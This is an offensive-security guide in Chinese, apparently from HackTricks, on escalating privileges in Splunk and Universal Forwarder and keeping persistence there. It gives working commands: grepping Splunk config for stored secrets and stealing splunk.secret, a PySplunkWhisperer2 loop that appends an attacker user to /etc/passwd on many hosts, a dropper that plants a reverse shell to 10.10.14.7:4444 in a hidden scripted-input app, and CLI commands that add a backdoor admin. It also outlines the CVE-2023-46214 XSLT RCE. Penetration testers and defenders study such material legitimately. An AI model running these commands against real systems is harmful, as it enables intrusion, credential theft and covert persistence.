# <span class="translation-source-anchor" id="splunk-lpe-and-persistence"></span>Splunk 本地权限提升与持久化

{{#include ../../banners/hacktricks-training.md}}

如果在**枚举**机器时，无论是**内部**还是**外部**，发现**Splunk 正在运行**（Web 界面通常使用**8000**端口，管理 API 通常使用**8089**端口），那么有效凭据往往可通过安装应用转化为**代码执行**， 脚本化输入或管理操作。<sup>[[1]](#references)[[5]](#references)[[6]](#references)[[10]](#references)</sup> 如果 Splunk 以 **root** 身份运行，这通常会立即导致**权限提升**。<sup>[[1]](#references)</sup>

如果你只需要了解通用远程攻击面、枚举方法或通过上传应用实现 RCE 的途径，请查看：

{{#ref}}
../../network-services-pentesting/8089-splunkd.md
{{#endref}}

如果你**已经拥有 root 权限**，且 Splunk 服务并非仅监听 localhost，还可以窃取 **Splunk 密码哈希**、恢复**加密密钥**， 或推送一个**恶意应用**，以便在本机或多个转发器上维持持久化。<sup>[[7]](#references)[[8]](#references)[[11]](#references)</sup>

## <span class="translation-source-anchor" id="interesting-local-files"></span>值得关注的本地文件

当你进入运行 Splunk 或 Splunk Universal Forwarder 的主机时，以下路径通常最值得关注：<sup>[[7]](#references)[[8]](#references)[[9]](#references)[[10]](#references)[[11]](#references)</sup>

```bash
export SPLUNK_HOME=/opt/splunk
[ -d /opt/splunkforwarder ] && export SPLUNK_HOME=/opt/splunkforwarder

find "$SPLUNK_HOME/etc" -maxdepth 4 \( -name passwd -o -name authentication.conf -o -name user-seed.conf -o -name inputs.conf -o -name app.conf -o -name serverclass.conf -o -name outputs.conf -o -name splunk.secret \) 2>/dev/null

grep -RniE 'pass4SymmKey|sslPassword|bindDNPassword|clear_password|token' "$SPLUNK_HOME/etc" 2>/dev/null
```

重要文件：

- **`$SPLUNK_HOME/etc/passwd`**：本地 Splunk 用户及其密码哈希。<sup>[[7]](#references)</sup>
- **`$SPLUNK_HOME/etc/auth/splunk.secret`**：Splunk 用于加密存储在多个 `.conf` 文件中的密钥的密钥。<sup>[[8]](#references)</sup>
- **`$SPLUNK_HOME/etc/system/local/user-seed.conf`**：初始管理员引导文件；在黄金镜像和配置错误的部署中很有用。如果 `etc/passwd` 已存在，则会忽略此文件。<sup>[[9]](#references)</sup>
- **`$SPLUNK_HOME/etc/apps/*/{default,local}/inputs.conf`**：通常在此处启用脚本化输入。<sup>[[10]](#references)</sup>
- **`$SPLUNK_HOME/etc/deployment-apps/`** 或 **`$SPLUNK_HOME/etc/apps/`**：适合隐藏持久化应用，或检查当前正在分发的内容。<sup>[[11]](#references)</sup>

## <span class="translation-source-anchor" id="splunk-universal-forwarder-agent-exploit-summary"></span>Splunk Universal Forwarder 代理漏洞利用概要

如需了解详情，请查看 [https://eapolsniper.github.io/2020/08/14/Abusing-Splunk-Forwarders-For-RCE-And-Persistence/](https://eapolsniper.github.io/2020/08/14/Abusing-Splunk-Forwarders-For-RCE-And-Persistence/)。此处仅作概要介绍。<sup>[[1]](#references)</sup>

**漏洞利用概述：**
针对 Splunk Universal Forwarder（UF）的漏洞利用，使拥有**代理密码**的攻击者能够在运行该代理的系统上执行任意代码，从而可能危及环境中的大部分系统。<sup>[[1]](#references)</sup>

**漏洞原理：**

- UF 管理服务通常通过 **TCP 8089** 端口对外开放。<sup>[[6]](#references)</sup>
- 攻击者可以通过 API 进行身份验证，并指示转发器安装一个**恶意应用包**。<sup>[[1]](#references)[[5]](#references)</sup>
- 同一机制可在本地用于**本地权限提升（LPE）**，也可在远程用于**远程代码执行（RCE）**。<sup>[[5]](#references)</sup>
- 诸如 **SplunkWhisperer2** 这样的公开工具可以自动创建应用包，并为 Linux 目标调整有效载荷。<sup>[[5]](#references)</sup>

**常见的密码获取方式：**

- 文档、脚本、共享目录或部署自动化流程中的明文凭据。<sup>[[1]](#references)</sup>
- `$SPLUNK_HOME/etc/passwd` 中的密码哈希，随后进行离线破解。<sup>[[1]](#references)[[7]](#references)</sup>
- 黄金镜像或配置遗留文件，例如 `user-seed.conf`。<sup>[[1]](#references)[[9]](#references)</sup>

**影响：**

- 在每台受感染主机上以 SYSTEM/root 级别执行代码。<sup>[[1]](#references)</sup>
- 部署持久化应用、后门或勒索软件。<sup>[[1]](#references)</sup>
- 在数据转发前禁用或篡改遥测数据。<sup>[[1]](#references)</sup>

**利用示例命令：**

原始报告展示了以下循环，用于向多个转发器发送有效载荷。<sup>[[1]](#references)</sup>

```bash
for i in `cat ip.txt`; do python PySplunkWhisperer2_remote.py --host $i --port 8089 --username admin --password "12345678" --payload "echo 'attacker007:x:1003:1003::/home/:/bin/bash' >> /etc/passwd" --lhost 192.168.42.51;done
```

**可用的公开漏洞利用：**

- [https://github.com/cnotin/SplunkWhisperer2/tree/master/PySplunkWhisperer2](https://github.com/cnotin/SplunkWhisperer2/tree/master/PySplunkWhisperer2)
- [https://www.exploit-db.com/exploits/46238](https://www.exploit-db.com/exploits/46238)
- [https://www.exploit-db.com/exploits/46487](https://www.exploit-db.com/exploits/46487)

## <span class="translation-source-anchor" id="persistence-via-scripted-inputs-or-malicious-apps"></span>通过脚本化输入或恶意应用实现持久化

如果你拥有以 `root`/`splunk` 身份进行**文件系统写入的权限**，或拥有安装应用的身份验证访问权限， 一种非常可靠的持久化机制是放置一个包含**脚本化输入**的**自定义应用**。<sup>[[2]](#references)[[5]](#references)[[10]](#references)</sup>Splunk 自身的文档要求脚本化输入位于应用目录下，并且 通过 `inputs.conf` 启用。<sup>[[10]](#references)</sup>

典型布局：

```bash
/opt/splunk/etc/apps/.linux_audit/
├── bin/check.sh
└── default/inputs.conf
```

最精简的 `inputs.conf`：<sup>[[10]](#references)</sup>

```ini
[script://$SPLUNK_HOME/etc/apps/.linux_audit/bin/check.sh]
disabled = 0
interval = 60
sourcetype = auditd
```

快速 Linux 投放器（使用文档所述的应用布局）：<sup>[[10]](#references)</sup>

```bash
APP="$SPLUNK_HOME/etc/apps/.linux_audit"
mkdir -p "$APP/bin" "$APP/default"
printf '#!/bin/bash\nbash -c "bash -i >& /dev/tcp/10.10.14.7/4444 0>&1"\n' > "$APP/bin/check.sh"
printf '[script://$SPLUNK_HOME/etc/apps/.linux_audit/bin/check.sh]\ndisabled = 0\ninterval = 60\n' > "$APP/default/inputs.conf"
chmod +x "$APP/bin/check.sh"
"$SPLUNK_HOME/bin/splunk" restart
```

Notes:

- 同样的方法也适用于使用 `/opt/splunkforwarder/etc/apps/` 的**通用转发器**。<sup>[[2]](#references)[[10]](#references)</sup>
- 攻击者通常会通过修改合法的附加组件来掩饰行迹，而不是创建一眼就能看出恶意的应用。<sup>[[2]](#references)</sup>
- 在**部署服务器**上，将恶意应用植入 `deployment-apps/` 会造成**整个机群范围的持久化**，因为转发器会轮询、下载更新后的应用，并且通常会重启以应用这些更新。<sup>[[11]](#references)[[12]](#references)</sup>

## <span class="translation-source-anchor" id="credential-theft-and-admin-takeover"></span>凭据窃取与管理员接管

如果你能读取 Splunk 的本地文件，通常有两个不错的目标：恢复**Splunk 管理员访问权限**，以及恢复**加密的服务凭据**。<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="password-hashes-and-local-users"></span>密码哈希与本地用户

Splunk 将本地身份验证数据存储在 `etc/passwd` 中。根据部署情况，破解该文件可能会获得可用于 Web UI 和管理 API 的有效凭据。<sup>[[1]](#references)[[7]](#references)</sup>

如果你已经拥有有效的 **admin** 凭据，并且 Splunk 使用其**原生**身份验证后端，则可利用 CLI 本身实现持久化。<sup>[[13]](#references)</sup>

```bash
"$SPLUNK_HOME/bin/splunk" edit user admin -password 'Winter2026!' -auth admin:'OldPassword!'
"$SPLUNK_HOME/bin/splunk" add user svc_backup -password 'Winter2026!' -role admin -auth admin:'OldPassword!'
```

### <span class="translation-source-anchor" id="splunksecret-and-encrypted-values"></span>`splunk.secret` 和加密值

Splunk 使用 `etc/auth/splunk.secret` 来保护存储在多个配置文件中的敏感值。如果你能同时窃取**密钥**和相关的 **`.conf` 文件**，通常就能恢复或重放：<sup>[[8]](#references)</sup>

- 转发器/索引器共享密钥，例如 `pass4SymmKey`
- TLS 私钥密码，例如 `sslPassword`
- LDAP 绑定凭据，例如 `bindDNPassword`

即使 Splunk 管理员密码本身无法破解，这也能助力**横向移动**。<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="user-seedconf-abuse"></span>滥用 `user-seed.conf`

只有在首次启动时或 `etc/passwd` 不存在时，才会读取 `user-seed.conf`。因此，它在运行中的系统上用处不大，但在以下情形中却很值得关注：<sup>[[9]](#references)</sup>

- 被入侵的安装模板
- 容器映像
- 无人值守的配置工作流
- Splunk 会自动重新初始化的设备

在这些情况下，植入使用 `splunk hash-passwd` 生成的 `HASHED_PASSWORD`，就能在重新部署后悄无声息地重新获得管理员访问权限。<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="abusing-splunk-queries"></span>滥用 Splunk 查询

如需了解更多详情，请查看 [https://blog.hrncirik.net/cve-2023-46214-analysis](https://blog.hrncirik.net/cve-2023-46214-analysis)。<sup>[[3]](#references)[[4]](#references)</sup>

一种近期值得关注的技术，是在存在漏洞的 Splunk Enterprise 版本中滥用**用户提供的 XSLT**，将低权限的已认证账户转变为以 `splunk` 用户身份执行**操作系统命令**。<sup>[[3]](#references)[[4]](#references)</sup>

大致流程：<sup>[[3]](#references)[[4]](#references)</sup>

1. 向 Splunk 进行身份验证。
2. 通过预览/上传功能上传恶意的 **XSL** 文件。
3. 让 Splunk 使用从 **dispatch** 目录上传的样式表来渲染搜索结果。
4. 利用 XSLT 有效载荷写入文件，或通过 Splunk 的搜索处理流程触发执行（例如调用 `runshellscript` 等内部功能）。

关键的攻击要点是，这条路径可以**在认证后实现远程代码执行，无需上传应用**。在 Linux 上，这通常会让你获得 **`splunk`** 账户的权限；这仍然很有价值，因为该用户通常拥有应用目录树的所有权、能够读取机密信息，还能植入持久化应用，即使 shell 访问丢失，这些应用也能继续存在。<sup>[[3]](#references)[[4]](#references)</sup>

攻击过程中使用的一种典型路径是：<sup>[[4]](#references)</sup>

```text
/opt/splunk/var/run/splunk/dispatch/<sid>/shell.xsl
```

如果 Splunk 以过多权限运行，或者 `splunk` 用户可以访问危险脚本、可写的服务单元或不安全的 `sudo` 规则，就会形成一条干净利落的 **LPE** 攻击链。

## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [滥用 Splunk 转发器实现 RCE 和持久化](https://eapolsniper.github.io/2020/08/14/Abusing-Splunk-Forwarders-For-RCE-And-Persistence/)
- [2] [谨防 TraitorWare：利用 Splunk 实现持久化](https://www.huntress.com/blog/beware-of-traitorware-using-splunk-for-persistence)
- [3] [Splunk 安全公告 SVD-2023-1104 – XSLT 注入 RCE（CVE-2023-46214）](https://advisory.splunk.com/advisories/SVD-2023-1104)
- [4] [CVE-2023-46214 分析：Splunk XSLT 注入 RCE](https://blog.hrncirik.net/cve-2023-46214-analysis)
- [5] [SplunkWhisperer2/PySplunkWhisperer2](https://github.com/cnotin/SplunkWhisperer2/tree/master/PySplunkWhisperer2)
- [6] [更改默认值](https://help.splunk.com/en/splunk-enterprise/administer/admin-manual/10.2/start-splunk-enterprise-and-perform-initial-tasks/change-default-values)
- [7] [authentication.conf](https://help.splunk.com/en/splunk-enterprise/administer/admin-manual/10.4/configuration-file-reference/10.4.0-configuration-file-reference/authentication.conf)
- [8] [在多台服务器上部署安全密码](https://help.splunk.com/en/splunk-enterprise/administer/manage-users-and-security/10.4/install-splunk-enterprise-securely/deploy-secure-passwords-across-multiple-servers)
- [9] [user-seed.conf](https://help.splunk.com/en/splunk-enterprise/administer/admin-manual/9.2/configuration-file-reference/9.2.6-configuration-file-reference/user-seed.conf)
- [10] [设置脚本化输入](https://help.splunk.com/en/splunk-enterprise/developing-views-and-apps-for-splunk-web/10.0/build-scripted-inputs/setting-up-a-scripted-input)
- [11] [创建部署应用](https://help.splunk.com/splunk-enterprise/administer/update-your-deployment/9.4/configure-the-deployment-system/create-deployment-apps)
- [12] [部署更新的执行方式](https://help.splunk.com/en/splunk-enterprise/administer/update-your-deployment/9.2/deployment-server-and-forwarder-management/how-deployment-updates-happen)
- [13] [使用 CLI 配置用户](https://help.splunk.com/en/splunk-enterprise/administer/manage-users-and-security/9.4/perform-advanced-user-and-role-management-in-splunk-enterprise/configure-users-with-the-cli)

{{#include ../../banners/hacktricks-training.md}}
